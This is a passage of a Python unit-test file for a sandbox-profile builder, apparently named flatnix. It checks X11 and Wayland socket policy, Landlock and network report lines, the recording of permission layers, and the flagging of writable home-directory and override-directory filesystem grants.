                overrides={"fake": {"replacePermissions": True, "permissions": wx, "x11": mode}},
                client="x11",
            )
            self.assertEqual(self.detected, [], mode)
            self.assertEqual((g.x11["effective"], g.x11["action"]), (mode, action))
            self.assertEqual(sorted(out["context"]["sockets"]), socks)
        # the global option is not a per-app key: detection runs
        g, _l, out = self.build(
            overrides={"fake": {"replacePermissions": True, "permissions": wx}},
            options={"x11": "wayland-preferred"},
            client="x11",
        )
        self.assertEqual(len(self.detected), 1)
        self.assertEqual(g.x11["action"], "kept-x11-client")
        # ... and deny never asks
        g, _l, out = self.build(
            overrides={"fake": {"replacePermissions": True, "permissions": wx}},
            options={"x11": "deny"},
            client="x11",
        )
        self.assertEqual(self.detected, [])
        self.assertEqual(out["context"]["sockets"], ["wayland"])

    def test_kept_x11_with_network(self):
        """X11 kept by the detection counts as granted X11: Landlock scopes
        signals only (withNetwork), nothing is withheld."""
        g, _l, _p = self.build(
            overrides={
                "fake": {
                    "replacePermissions": True,
                    "permissions": ["--socket=wayland", "--socket=x11", "--share=network"],
                }
            },
            client="x11",
        )
        self.assertTrue(g.x11["withNetwork"])
        self.assertFalse(g.x11["withheldWithNetwork"])
        self.assertFalse(g.x11["tcpWithHome"])

    def test_strict_unchanged(self):
        g, layers, _perms = self.build()
        self.assertEqual(layers, ["strict"])
        self.assertEqual(g.x11["action"], "none")
        self.assertFalse(g.x11["userGranted"])

    def test_per_app_key_by_pname_and_app_id(self):
        perms_x11 = ["--socket=x11"]
        g, _layers, perms = self.build(
            overrides={"fake": {"permissions": perms_x11, "x11": "flatpak"}},
            options={"x11": "deny"},
        )
        self.assertEqual((g.x11["mode"], g.x11["action"]), ("flatpak", "none"))
        self.assertIn("x11", perms["context"]["sockets"])
        g, _l, perms = self.build(
            overrides={"org.example.Fake": {"x11": "deny", "landlock": "require"}},
        )
        self.assertEqual((g.x11["mode"], g.x11["action"]), ("deny", "denied"))
        self.assertEqual(perms["context"]["sockets"], ["wayland"])
        self.assertEqual(g.landlock, "require")
        # the package-name entry is applied after the app-ID entry and wins
        g, _l, _p = self.build(
            overrides={"org.example.Fake": {"x11": "deny"}, "fake": {"x11": "flatpak"}},
        )
        self.assertEqual(g.x11["mode"], "flatpak")

    def test_invalid_values(self):
        from flatnix_mkprofile.wrap import BuildError

        with self.assertRaises(BuildError):
            self.build(options={"x11": "never"})
        with self.assertRaises(BuildError):
            self.build(overrides={"fake": {"landlock": "yes"}})

    def test_x11_with_network(self):
        g, _l, _p = self.build(
            overrides={
                "fake": {
                    "replacePermissions": True,
                    "permissions": ["--socket=x11", "--share=network"],
                }
            }
        )
        self.assertEqual(g.x11["action"], "kept-x11-only")
        self.assertTrue(g.x11["withNetwork"])
        self.assertFalse(g.x11["withheldWithNetwork"])

    def test_x11_withheld_with_network(self):
        perms = ["--socket=wayland", "--socket=x11", "--share=network"]
        for mode, withheld in (("deny", True), ("wayland-preferred", True), ("flatpak", False)):
            g, _l, _p = self.build(
                overrides={
                    "fake": {
                        "replacePermissions": True,
                        "permissions": perms,
                        "x11": mode,
                        "landlock": "off",
                    }
                }
            )
            self.assertEqual(g.x11["withheldWithNetwork"], withheld, mode)
            self.assertEqual(g.x11["withNetwork"], not withheld, mode)
            self.assertIs(g.x11["network"], True, mode)
        # no network: nothing reachable
        g, _l, _p = self.build(
            overrides={
                "fake": {"replacePermissions": True, "permissions": perms[:2], "x11": "deny"}
            }
        )
        self.assertFalse(g.x11["withheldWithNetwork"])
        self.assertIs(g.x11["network"], False)

    def test_landlock_off_network_report(self):
        """An app with the network and landlock = off is marked in the
        report under every X11 policy, also without X11 (security-tradeoffs.md
        1.2); without the network or with Landlock on it is not."""
        from flatnix_mkprofile.cli import x11_flags

        def lines(perms, landlock, x11=None):
            ov = {"replacePermissions": True, "permissions": perms, "landlock": landlock}
            if x11 is not None:
                ov["x11"] = x11
            g, _l, _p = self.build(overrides={"fake": ov})
            gd = {"x11": g.x11, "landlock": g.landlock}
            return [ln for ln in x11_flags(gd) if "landlock = off" in ln]

        net = ["--socket=wayland", "--share=network"]
        for x11, want in (
            ("flatpak", "NOTE: landlock = off with the network"),
            # the policy withholds X11: the more specific line, not both
            ("wayland-preferred", "NOTE: X11 withheld, but landlock = off"),
            ("deny", "NOTE: X11 withheld, but landlock = off"),
        ):
            got = lines(net, "off", x11)
            self.assertEqual(len(got), 1, x11)
            self.assertTrue(got[0].startswith(want), (x11, got))
            for ll in ("auto", "require"):
                self.assertEqual(lines(net, ll, x11), [], (x11, ll))
        got = lines(net + ["--socket=x11"], "off", "flatpak")
        self.assertEqual(len(got), 1)
        self.assertTrue(got[0].startswith("NOTE: landlock = off with the network"))
        self.assertEqual(lines(["--socket=wayland"], "off", "flatpak"), [])

    def test_conditional_network_report(self):
        """A conditional network grant counts as the network for the report
        whenever its condition can hold at launch (the launcher's
        compute_allowed): `true`, `has-wayland`, `!has-wayland`, `!false`.
        One that never holds (`false`, `!true`) does not."""
        from flatnix_mkprofile.cli import x11_flags

        def build(cond, x11):
            perms = ["--socket=wayland", "--socket=x11", f"--share-if=network:{cond}"]
            ov = {"replacePermissions": True, "permissions": perms, "landlock": "off", "x11": x11}
            g, _l, _p = self.build(overrides={"fake": ov})
            return g

        def lines(g):
            gd = {"x11": g.x11, "landlock": g.landlock}
            return [ln for ln in x11_flags(gd) if "landlock = off" in ln]

        for cond in ("true", "has-wayland", "!has-wayland", "!false"):
            g = build(cond, "flatpak")
            self.assertIs(g.x11["network"], True, cond)
            self.assertIs(g.x11["withNetwork"], True, cond)
            got = lines(g)
            self.assertEqual(len(got), 1, (cond, got))
            self.assertTrue(got[0].startswith("NOTE: landlock = off with the network"), got)
            g = build(cond, "deny")
            self.assertIs(g.x11["withheldWithNetwork"], True, cond)
            got = lines(g)
            self.assertEqual(len(got), 1, (cond, got))
            self.assertTrue(got[0].startswith("NOTE: X11 withheld, but landlock = off"), got)
        for cond in ("false", "!true"):
            for x11 in ("flatpak", "deny"):
                g = build(cond, x11)
                self.assertIs(g.x11["network"], False, (cond, x11))
                self.assertFalse(g.x11["withNetwork"], (cond, x11))
                self.assertFalse(g.x11["withheldWithNetwork"], (cond, x11))
                self.assertEqual(lines(g), [], (cond, x11))

    def test_no_toolkit_settings(self):
        """The policy adds no per-toolkit variables or arguments and no
        wayland grant for a detected Electron/Chromium runtime (no per-tool
        knowledge, wayland-only.md 0)."""
        for kind in ("electron", "chromium"):
            g, layers, perms = self.build(kind=kind)
            self.assertFalse(any(ln.startswith("nix-ozone") for ln in layers), layers)
            env = perms["environment"]
            for k in ("ELECTRON_OZONE_PLATFORM_HINT", "NIXOS_OZONE_WL"):
                self.assertNotIn(k, env)
            self.assertFalse(any("ozone" in a for a in g.extra_args), g.extra_args)
            # x11-only: kept (CHECK), not upgraded to wayland
            g, layers, perms = self.build(
                kind=kind,
                overrides={"fake": {"replacePermissions": True, "permissions": ["--socket=x11"]}},
            )
            self.assertEqual(g.x11["action"], "kept-x11-only")
            self.assertEqual(perms["context"]["sockets"], ["x11"])
            g, layers, perms = self.build(
                kind=kind,
                overrides={
                    "fake": {
                        "replacePermissions": True,
                        "permissions": ["--socket=x11"],
                        "x11": "deny",
                    }
                },
            )
            self.assertEqual(g.x11["action"], "no-display")
            self.assertEqual(perms["context"]["sockets"], [])

    def test_tcp_display_with_home(self):
        """X11 withheld from a network app: a TCP X server stays reachable;
        with home (or host) access the app can also read the cookie, so the
        manifest flags it (wayland-only.md 8, TCP X displays)."""
        base = ["--socket=wayland", "--socket=x11", "--share=network"]
        for fs, mode, want in (
            ("--filesystem=home", "deny", True),
            ("--filesystem=host", "deny", True),
            ("--filesystem=home:ro", "wayland-preferred", True),
            ("--filesystem=xdg-download", "deny", False),
            ("--filesystem=home", "flatpak", False),
        ):
            g, _l, _p = self.build(
                overrides={
                    "fake": {"replacePermissions": True, "permissions": base + [fs], "x11": mode}
                }
            )
            self.assertEqual(g.x11["tcpWithHome"], want, (fs, mode))
        # no network: nothing to reach
        g, _l, _p = self.build(
            overrides={
                "fake": {
                    "replacePermissions": True,
                    "permissions": base[:2] + ["--filesystem=home"],
                    "x11": "deny",
                }
            }
        )
        self.assertFalse(g.x11["tcpWithHome"])
        # X11 kept (x11-only app): it has X11 anyway, no extra flag
        g, _l, _p = self.build(
            overrides={
                "fake": {
                    "replacePermissions": True,
                    "permissions": ["--socket=x11", "--share=network", "--filesystem=home"],
                }
            }
        )
        self.assertFalse(g.x11["tcpWithHome"])

    def test_report_lines(self):
        from flatnix_mkprofile.cli import x11_flags

        def flags(action, mode="wayland-preferred", **kw):
            return x11_flags({"x11": {"mode": mode, "action": action, **kw}, "landlock": "auto"})

        self.assertIn("NOTE: X11 app: can read input of other X11 apps", flags("kept-x11-only")[0])
        # security-tradeoffs.md 2.4: kept by fhs.x11 = "declared"
        line = flags("kept-fhs-declared")[0]
        self.assertTrue(line.startswith("NOTE: X11 kept (fhs.x11 = declared): "), line)
        self.assertIn('its profile gets x11 = "flatpak" instead of wayland-preferred', line)
        self.assertIn('apps.<name>.x11 = "wayland-preferred"', line)
        # wayland-only.md 2.6: kept on X11-only evidence
        x = {"program": "jre/lib/libawt_xawt.so", "symbol": "XOpenDisplay"}
        w = {"found": False, "programs": ["bin/a"], "complete": True, "x11": x}
        line = flags("kept-x11-client", detection=w)[0]
        self.assertTrue(
            line.startswith(
                "NOTE: X11 kept: jre/lib/libawt_xawt.so uses X11 (imports XOpenDisplay)"
                " and has no Wayland client code"
            ),
            line,
        )
        self.assertIn('apps.<name>.x11 = "wayland-preferred"', line)
        # the effective policy, not only the mode
        self.assertIn('its profile gets x11 = "flatpak" instead of wayland-preferred', line)
        # ... forced by a wrapper or the app's environment
        for prog, who in (("bin/ppsspp", "bin/ppsspp"), (None, "the app's environment")):
            x = {"program": prog, "setting": "SDL_VIDEODRIVER=x11"}
            w = {"found": True, "programs": ["bin/ppsspp"], "complete": True, "x11": x}
            line = flags("kept-x11-client", detection=w)[0]
            self.assertTrue(
                line.startswith(
                    f"NOTE: X11 kept: {who} sets SDL_VIDEODRIVER=x11, which selects X11"
                    " whatever Wayland code the app has"
                ),
                line,
            )
            self.assertIn("instead of wayland-preferred", line)
        # ... or in a program's own code
        x = {"program": "opt/app/launcher", "setting": "QT_QPA_PLATFORM=xcb", "inCode": True}
        w = {"found": True, "programs": ["bin/app"], "complete": True, "x11": x}
        line = flags("kept-x11-client", detection=w)[0]
        self.assertTrue(
            line.startswith(
                "NOTE: X11 kept: opt/app/launcher sets QT_QPA_PLATFORM=xcb in its own code,"
                " which selects X11 whatever Wayland code the app has"
            ),
            line,
        )
        # ... and removed without it (fail-closed)
        w = {"found": False, "programs": ["bin/a"], "complete": True, "x11": None}
        line = flags("fallback", detection=w)[0]
        self.assertEqual(
            line,
            "CHECK: X11 removed (wayland-preferred): no Wayland window code found, but no"
            " X11-only evidence either. If the app shows no window, set"
            ' apps.<name>.x11 = "flatpak"',
        )
        w = {"found": False, "programs": ["bin/a"], "complete": False, "x11": None}
        line = flags("fallback", detection=w)[0]
        self.assertIn("the search was incomplete, so X11-only evidence does not count", line)
        w = {"found": True, "evidence": "bin/a -> gtk+3-3.24/lib/libgdk-3.so.0"}
        line = flags("fallback", detection=w)[0]
        self.assertIn("(Wayland client support: gtk+3-3.24/lib/libgdk-3.so.0)", line)
        # Wayland client code found: the app most likely opens a window
        self.assertTrue(line.startswith("NOTE: x11 -> fallback-x11"), line)
        self.assertIn("will not start", flags("no-display", "deny")[0])
        self.assertIn("apps.<name>.permissions", flags("fallback", userGranted=True)[0])
        # a rewritten app may lose its only display: CHECK, not NOTE
        self.assertTrue(flags("fallback")[0].startswith("CHECK: x11 -> fallback-x11"))
        self.assertIn('apps.<name>.x11 = "flatpak"', flags("fallback")[0])
        self.assertEqual(flags("none"), [])
        # X11 withheld from a network app without the abstract-socket scope
        off = {"landlock": "off"}
        for mode, action in (("deny", "denied"), ("wayland-preferred", "fallback")):
            g = {"x11": {"mode": mode, "action": action, "withheldWithNetwork": True}}
            self.assertIn("landlock = off with the network", x11_flags(g | off)[-1])
            self.assertFalse(
                any("landlock = off" in ln for ln in x11_flags(g | {"landlock": "auto"}))
            )
        self.assertIn("abstract-socket scoping off", flags("kept-x11-only", withNetwork=True)[1])
        # TCP X display + cookie readable: a NOTE (as under Flatpak) in
        # every landlock mode
        for ll in ("auto", "require", "off"):
            g = {"x11": {"mode": "deny", "action": "denied", "tcpWithHome": True}, "landlock": ll}
            self.assertTrue(any(ln.startswith("NOTE:") and "TCP" in ln for ln in x11_flags(g)), ll)
            # the build cannot see the host: the line points at the launch-time check
            self.assertTrue(any("The launcher warns at start" in ln for ln in x11_flags(g)), ll)
        self.assertFalse(any("TCP" in ln for ln in flags("denied", "deny")))
        # landlock = off with the network: a CHECK whatever the X11 policy,
        # with X11 kept or without X11 at all (security-tradeoffs.md 1.2)
        for x in (
            {"mode": "flatpak", "action": "none", "withNetwork": True, "network": True},
            {"mode": "flatpak", "action": "none", "network": True},
            {"mode": "wayland-preferred", "action": "kept-x11-only", "network": True},
        ):
            lines = [ln for ln in x11_flags({"x11": x, "landlock": "off"}) if "landlock" in ln]
            self.assertEqual(len(lines), 1, x)
            self.assertTrue(lines[0].startswith("NOTE: landlock = off with the network"), x)
            # the signal-only line is for a working Landlock, not for off
            self.assertFalse(
                any("signals only" in ln for ln in x11_flags({"x11": x, "landlock": "off"}))
            )
            for ll in ("auto", "require"):
                self.assertFalse(
                    any("landlock = off" in ln for ln in x11_flags({"x11": x, "landlock": ll})),
                    (x, ll),
                )
        self.assertEqual(
            x11_flags(
                {
                    "x11": {
                        "mode": "flatpak",
                        "action": "none",
                        "withNetwork": True,
                        "network": True,
                    },
                    "landlock": "auto",
                }
            ),
            [
                "NOTE: X11 + network: abstract-socket scoping off (Landlock scopes signals"
                " only, Flatpak scopes neither)"
            ],
        )
        # without the network the sandbox has its own network namespace:
        # host abstract sockets are out of reach, no CHECK
        for x in (
            {"mode": "flatpak", "action": "none", "network": False},
            {"mode": "flatpak", "action": "none"},
        ):
            self.assertEqual(x11_flags({"x11": x, "landlock": "off"}), [], x)
        # X11 withheld: only the more specific line, not both
        for mode, action in (("deny", "denied"), ("wayland-preferred", "fallback")):
            g = {
                "x11": {
                    "mode": mode,
                    "action": action,
                    "withheldWithNetwork": True,
                    "network": True,
                },
                "landlock": "off",
            }
            lines = [ln for ln in x11_flags(g) if "landlock = off" in ln]
            self.assertEqual(len(lines), 1, mode)
            self.assertTrue(lines[0].startswith("NOTE: X11 withheld, but landlock = off"), mode)


class PermissionOrigins(unittest.TestCase):
    """build_permissions records what each layer itself set (g.layer_grants),
    which the profile carries as match.layerGrants only with
    permissionOrigins (`flatnix permissions`, docs/configuration.md)."""

    class DB:
        arch = "x86_64"

        def entry(self, app_id):
            return {
                "context": {"filesystems": ["home", "xdg-download"], "sockets": ["wayland", "x11"]}
            }

    def build(self, overrides=None, matched=True):
        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        p.db = self.DB()
        p.nix_overrides = {"org.example.Fake": ["--env=FAKE_PORTAL=1"]}
        g.res = {
            "matched": matched,
            "confirmed": matched,
            "method": "metainfo",
            "eolRebasedFrom": None,
        }
        _source, layers, perms, _env, _ctx = p.build_permissions(g)
        return g, layers, perms

    def test_layers_in_order(self):
        user = ["--nofilesystem=home", "--filesystem=xdg-pictures:ro"]
        g, layers, perms = self.build({"fake": {"permissions": user, "environment": {"FOO": "1"}}})
        names = [r["layer"] for r in g.layer_grants]
        self.assertEqual(
            names,
            [
                "flathub:org.example.Fake",
                "nix-overrides:org.example.Fake",
                "module:apps.fake",
                "policy:x11=wayland-preferred",
            ],
        )
        # every applied layer that sets something is recorded
        self.assertEqual([n for n in layers if n in names], names)
        flathub, nixov, mine, x11 = g.layer_grants
        self.assertEqual(flathub["permissions"]["context"]["filesystems"], ["home", "xdg-download"])
        self.assertEqual(sorted(flathub["permissions"]["context"]["sockets"]), ["wayland", "x11"])
        self.assertEqual(nixov["permissions"]["environment"], {"FAKE_PORTAL": "1"})
        self.assertNotIn("args", flathub)
        # the user's entry as written, and what it set
        self.assertEqual(mine["args"], user)
        self.assertEqual(mine["option"], "apps.fake.permissions")
        self.assertEqual(
            mine["permissions"]["context"]["filesystems"], ["!home", "xdg-pictures:ro"]
        )
        self.assertEqual(mine["permissions"]["environment"], {"FOO": "1"})
        # the X11 policy: only what it added, not the wayland it kept
        self.assertEqual(x11["permissions"]["context"]["sockets"], ["fallback-x11"])
        # the effective profile is unchanged by the recording
        self.assertEqual(sorted(perms["context"]["sockets"]), ["fallback-x11", "wayland"])

    def test_app_id_key_option_is_a_nix_path(self):
        # an entry keyed by app ID: the recorded option quotes the key, so
        # `flatnix permissions --nix` prints a path that evaluates
        user = ["--nofilesystem=home"]
        p, g = DisplayPolicyLayer.plan(self, overrides={"org.example.Fake": {"permissions": user}})
        p.spec["origin"] = {"apps": "security.flatnix.apps"}
        p.db = self.DB()
        g.res = {"matched": True, "confirmed": True, "method": "metainfo", "eolRebasedFrom": None}
        p.build_permissions(g)
        mine = [r for r in g.layer_grants if r["layer"] == "module:apps.org.example.Fake"]
        self.assertEqual(len(mine), 1, g.layer_grants)
        self.assertEqual(mine[0]["option"], 'security.flatnix.apps."org.example.Fake".permissions')

    def test_strict_base(self):
        g, _layers, _perms = self.build(matched=False)
        self.assertEqual(g.layer_grants[0]["layer"], "strict")
        self.assertEqual(
            g.layer_grants[0]["permissions"],
            C.strict_context().profile_permissions(),
        )

    def test_records_fit_the_profile_schema(self):
        # a closed object, as the launcher's deny_unknown_fields
        with open(SCHEMA) as f:
            schema = json.load(f)
        item = schema["$defs"]["match"]["properties"]["layerGrants"]["items"]
        self.assertIs(item.get("additionalProperties"), False)
        perm_keys = set(schema["$defs"]["permissions"]["required"])
        g, _layers, _perms = self.build({"fake": {"permissions": ["--share=network"]}})
        for r in g.layer_grants:
            self.assertLessEqual(set(r), set(item["properties"]), r["layer"])
            self.assertLessEqual(set(item["required"]), set(r), r["layer"])
            self.assertEqual(set(r["permissions"]), perm_keys, r["layer"])


class UserHomeGrants(unittest.TestCase):
    """build_permissions: the writable home grants that apps.<name> entries
    add are listed (userHomeGrants) and the report marks them CHECK
    (docs/configuration.md, "Sharing data with unsandboxed programs")."""

    def build(self, overrides):
        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        p.build_permissions(g)
        return g.user_home_grants

    def test_writable_home_grants_listed(self):
        perms = [
            "--filesystem=~/.local/share/foo",
            "--filesystem=~/.local/bin:create",
            "--filesystem=xdg-documents",
            "--filesystem=xdg-config/bar:ro",  # read-only
            "--filesystem=/srv/data",  # not the home directory
            "--filesystem=xdg-run/pipewire-0",  # the runtime directory
            "--filesystem=host-os",
            "--filesystem=~/gone",
            "--nofilesystem=~/gone",  # revoked again
            "--filesystem=/home/alice/Projects",  # the home directory, spelled absolute
            "--filesystem=/var/home/alice/.config/x",
            "--filesystem=/root/.local/bin",
            "--filesystem=/homework",  # not the home directory
        ]
        got = self.build({"fake": {"permissions": perms}})
        self.assertEqual(
            got,
            [
                {"grant": "~/.local/share/foo", "option": "apps.fake.permissions"},
                {"grant": "~/.local/bin:create", "option": "apps.fake.permissions"},
                {"grant": "xdg-documents", "option": "apps.fake.permissions"},
                {"grant": "/home/alice/Projects", "option": "apps.fake.permissions"},
                {"grant": "/var/home/alice/.config/x", "option": "apps.fake.permissions"},
                {"grant": "/root/.local/bin", "option": "apps.fake.permissions"},
            ],
        )

    def test_home_and_host(self):
        for fs in ("home", "~", "host", "host-root", "home/sub", "xdg-data/x", "/home", "/var"):
            got = self.build({"fake": {"permissions": [f"--filesystem={fs}"]}})
            self.assertEqual(len(got), 1, fs)
        self.assertEqual(self.build({"fake": {"permissions": ["--filesystem=home:ro"]}}), [])

    def test_option_and_later_entries(self):
        # the app-ID entry first, the package-name entry after it (override_entries)
        got = self.build(
            {
                "org.example.Fake": {"permissions": ["--filesystem=~/a", "--filesystem=~/b"]},
                "fake": {"permissions": ["--filesystem=~/a:ro"]},
            }
        )
        self.assertEqual(got, [{"grant": "~/b", "option": 'apps."org.example.Fake".permissions'}])

    def test_extra_binds(self):
        binds = [
            {"src": "~/shared", "mode": "rw"},
            {"src": "~/readonly", "mode": "ro"},
            {"src": "/srv/x", "mode": "rw"},
            {"src": "/home/alice/shared", "mode": "rw"},
            {"src": "/home/alice/readonly", "mode": "ro"},
        ]
        got = self.build({"fake": {"extraBinds": binds}})
        self.assertEqual(
            got,
            [
                {"grant": "~/shared", "option": "apps.fake.extraBinds"},
                {"grant": "/home/alice/shared", "option": "apps.fake.extraBinds"},
            ],
        )

    def test_absolute_home_paths(self):
        # a path under /home or /root is in some user's home directory,
        # whoever's it is; /homework is not, nor is a read-only grant
        perms = [
            "--filesystem=/home/alice/.local/bin",
            "--filesystem=/home//bob/./x:create",
            "--filesystem=/root/.bashrc",
            "--filesystem=/home",
            "--filesystem=/home/alice/ro:ro",
            "--filesystem=/homework",
            "--filesystem=/rootfs",
        ]
        got = self.build({"fake": {"permissions": perms}})
        self.assertEqual(
            [x["grant"] for x in got],
            ["/home/alice/.local/bin", "/home/bob/x:create", "/root/.bashrc", "/home"],
        )
        self.assertTrue(C.home_filesystem("/home/alice"))
        self.assertTrue(C.home_filesystem("/root"))
        self.assertFalse(C.home_filesystem("/homework"))
        self.assertFalse(C.home_filesystem("/srv/home"))
        # /var/home/<user> (systems where /home links there), and the
        # directories that contain home directories
        self.assertTrue(C.home_filesystem("/var/home/alice/x"))
        self.assertTrue(C.home_filesystem("/var/home"))
        self.assertTrue(C.home_filesystem("/var"))
        self.assertFalse(C.home_filesystem("/var/lib"))
        binds = [
            {"src": "/home/alice/x", "mode": "rw"},
            {"src": "/home/alice/ro", "mode": "ro"},
            {"src": "/homework", "mode": "rw"},
            {"src": "/root/y", "dest": "/srv/y", "mode": "rw"},
        ]
        got = self.build({"fake": {"extraBinds": binds}})
        self.assertEqual(
            got,
            [
                {"grant": "/home/alice/x", "option": "apps.fake.extraBinds"},
                {"grant": "/root/y", "option": "apps.fake.extraBinds"},
            ],
        )

    def test_report_check(self):
        from flatnix_mkprofile.cli import _row_lines, user_home_check

        self.assertIsNone(user_home_check([]))
        grants = [
            {"grant": "~/.local/bin:create", "option": "apps.fake.permissions"},
            {"grant": "xdg-data/foo", "option": "apps.fake.permissions"},
        ]
        line = user_home_check(grants)
        self.assertTrue(
            line.startswith(
                "NOTE: writable home grant added by apps.fake.permissions"
                " (~/.local/bin:create xdg-data/foo): unsandboxed programs"
            ),
            line,
        )
        self.assertIn("Sharing data with unsandboxed programs", line)
        g = {
            "appId": "org.example.Fake",
            "method": "own-id",
            "source": "flathub",
            "userHomeGrants": grants,
        }
        r = {"package": "fake-1.0", "decision": "wrapped", "reason": None, "groups": [g]}
        self.assertIn(line, "\n".join(_row_lines(r)))
        # an unwrapped group has no sandbox to share from
        r["groups"] = [g | {"passthrough": "excluded"}]
        self.assertNotIn("writable home grant", "\n".join(_row_lines(r)))


class RuntimeOverridePlanters(unittest.TestCase):
    """security-tradeoffs.md 4.7: with runtimeOverrides on, the report says
    that launch-time files can grant past it, and lists the wrapped apps
    whose writable grants reach ~/.local/share/flatnix/overrides (they can
    plant such a file)."""

    NOTE = (
        "NOTE: runtimeOverrides is on: files in /etc/flatnix/overrides and"
        " ~/.local/share/flatnix/overrides (in the home directory of the user database,"
        " whatever $HOME and $XDG_DATA_HOME are) can grant"
        " at launch, including grants flatnix never takes from Flathub"
        " (security-tradeoffs.md 4.3). This report shows the build-time permissions:"
        " check an app's effective ones with flatnix-run --show-permissions <appId>"
    )

    def build(self, overrides):
        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        p.build_permissions(g)
        return g.override_dir_grants

    def test_grants_that_reach_the_directory(self):
        for fs in (
            "home",
            "host",
            "host-root",
            "xdg-data",
            "~/.local",
            "~/.local/share",
            "xdg-data/flatnix",
            "~/.local/share/flatnix/overrides",
            "home:create",
            # absolute spellings of the home directory and the paths above it
            "/home",
            "/home/alice",
            "/home/alice/.local",
            "/home/alice/.local/share",
            "/home/alice/.local/share/flatnix/overrides",
            "/var/home/alice/.local/share",
            "/var",
            "/var/home",
            "/root",
            "/root/.local/share/flatnix",
        ):
            got = self.build({"fake": {"permissions": [f"--filesystem={fs}"]}})
            self.assertEqual(got, [fs], fs)
        # spelled with "//", "/./" or a trailing "/": the canonical path
        got = self.build({"fake": {"permissions": ["--filesystem=/home//alice/./.local/"]}})
        self.assertEqual(got, ["/home/alice/.local"])
        for fs in (
            "home:ro",
            "xdg-data:ro",
            "xdg-data/foo",
            "xdg-data/flatnix-other",
            "xdg-data/flatnix/overrides/x",
            "xdg-config",
            "xdg-documents",
            "~/.local/bin",
            "host-os",
            "/srv/data",
            "/home:ro",
            "/home/alice/Documents",
            "/home/alice/.local/share/foo",
            "/home/alice/.local/bin",
            "/homework",
            "/var/lib",
            "/root/.config",
        ):
            self.assertEqual(self.build({"fake": {"permissions": [f"--filesystem={fs}"]}}), [], fs)
        binds = [
            {"src": "~/.local/share", "mode": "rw"},
            {"src": "~/.local", "mode": "ro"},
            {"src": "~/Documents", "mode": "rw"},
            {"src": "/home", "mode": "rw"},
            {"src": "/home/alice/.local", "mode": "rw"},
            {"src": "/home/alice/.local/share", "mode": "ro"},
            {"src": "/home/alice/Music", "mode": "rw"},
        ]
        self.assertEqual(
            self.build({"fake": {"extraBinds": binds}}),
            ["~/.local/share", "/home", "/home/alice/.local"],
        )
        # revoked again by a later entry
        self.assertEqual(
            self.build(
                {
                    "org.example.Fake": {"permissions": ["--filesystem=xdg-data"]},
                    "fake": {"permissions": ["--filesystem=xdg-data:ro"]},
                }
            ),
            [],
        )

    def test_report_lines(self):
        from flatnix_mkprofile.cli import runtime_override_lines

        def row(pkg, decision="wrapped", **g):
            return {
                "package": pkg,
                "pname": pkg.split("-")[0],
                "decision": decision,
                "groups": [{"appId": "org.example." + pkg.split("-")[0], **g}],
            }

        rows = [
            row("planter-1", overrideDirGrants=["home", "~/.local/share"]),
            row("narrow-1", overrideDirGrants=[]),
            row("excluded-1", overrideDirGrants=["home"], passthrough="excluded"),
            # not sandboxed: nothing to plant from, whatever its grants
            row("plain-1", decision="not-wrapped", overrideDirGrants=["home"]),
        ]
        self.assertEqual(runtime_override_lines(False, rows), [])
        self.assertEqual(runtime_override_lines(None, rows), [])
        lines = runtime_override_lines(True, rows)
        self.assertEqual(lines[0], self.NOTE)
        self.assertIn(
            "    {:<40} {:<40} {}".format("planter", "org.example.planter", "home ~/.local/share"),
            lines,
        )
        text = "\n".join(lines)
        self.assertIn("can write ~/.local/share/flatnix/overrides", text)
        for other in ("narrow", "excluded", "plain"):
            self.assertNotIn(other, text)
        # on, and no app can plant a file: the NOTE alone
        self.assertEqual(runtime_override_lines(True, rows[1:]), [self.NOTE])

    def test_report(self):
        from flatnix_mkprofile.cli import cmd_report

        def run(flag):
            with tempfile.TemporaryDirectory() as d:
                out = os.path.join(d, "out")
                attrs = os.path.join(d, "attrs.json")
                flatnix = {"report": [], "spawn": None, "database": None, "sections": []}
                if flag is not None:
                    flatnix["runtimeOverrides"] = flag
                with open(attrs, "w", encoding="utf-8") as f:
                    json.dump({"flatnix": flatnix, "outputs": {"out": out}}, f)
                with mock.patch.dict(os.environ, {"NIX_ATTRS_JSON_FILE": attrs}):
                    cmd_report([])
                with open(os.path.join(out, "report.txt"), encoding="utf-8") as f:
                    txt = f.read()
                with open(os.path.join(out, "report.json"), encoding="utf-8") as f:
                    rep = json.load(f)
                return txt, rep

        txt, rep = run(True)
        # after the summary and the Likely not to start line
        self.assertEqual(report_entries(txt)[2], self.NOTE)
        self.assertIs(rep["runtimeOverrides"], True)
        for flag in (False, None):
            txt, rep = run(flag)
            self.assertNotIn("runtimeOverrides", txt, flag)
            self.assertIs(rep["runtimeOverrides"], False, flag)


class BroadGrantsCheck(unittest.TestCase):
    """broadGrantsCheck = "error" (docs/security-tradeoffs.md 4.2): a broad
    filesystem grant of the Flathub entry that survives the apps.<name>
    layers and that no apps.<name>.acknowledgedBroadGrants lists stops the
    build. It runs after build-time app ID resolution, so it also sees apps
    that only their metainfo, desktop file or binary identifies."""

    class DB:
        arch = "x86_64"

        def __init__(self, filesystems):
            self.filesystems = filesystems

        def entry(self, app_id):
            return {"context": {"filesystems": self.filesystems, "sockets": ["wayland"]}}

    def build(self, check=None, overrides=None, eol=None, filesystems=None, pname="fake"):
        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        if check is not None:
            p.spec["broadGrantsCheck"] = check
        p.group_pname = lambda _g: pname
        p.db = self.DB(filesystems or ["home", "xdg-download"])
        # identified at build time (metainfo), not by a curated alias
        g.res = {"matched": True, "confirmed": True, "method": "metainfo", "eolRebasedFrom": eol}
        p.build_permissions(g)
        return g.broad_grants

    def fails(self, **kw):
        with self.assertRaises(W.BuildError) as e:
            self.build(**kw)
        return str(e.exception)

    def test_off(self):
        # the default, and the explicit value: listed, never an error
        self.assertEqual(self.build(), ["home"])
        self.assertEqual(self.build("off"), ["home"])

    def test_error_fails(self):
        msg = self.fails(check="error")
        self.assertIn("fake-1.0", msg)
        self.assertIn("org.example.Fake", msg)
        self.assertIn("broad Flathub filesystem grant home,", msg)
        self.assertIn('apps.fake.permissions = [ "--nofilesystem=home" ];', msg)
        self.assertIn('apps.fake.acknowledgedBroadGrants = [ "home" ];', msg)

    def test_acknowledged_by_app_id(self):
        ack = {"org.example.Fake": {"acknowledgedBroadGrants": ["home"]}}
        self.assertEqual(self.build("error", ack), ["home"])

    def test_acknowledged_by_pname(self):
        ack = {"fake": {"acknowledgedBroadGrants": ["home"]}}
        self.assertEqual(self.build("error", ack), ["home"])
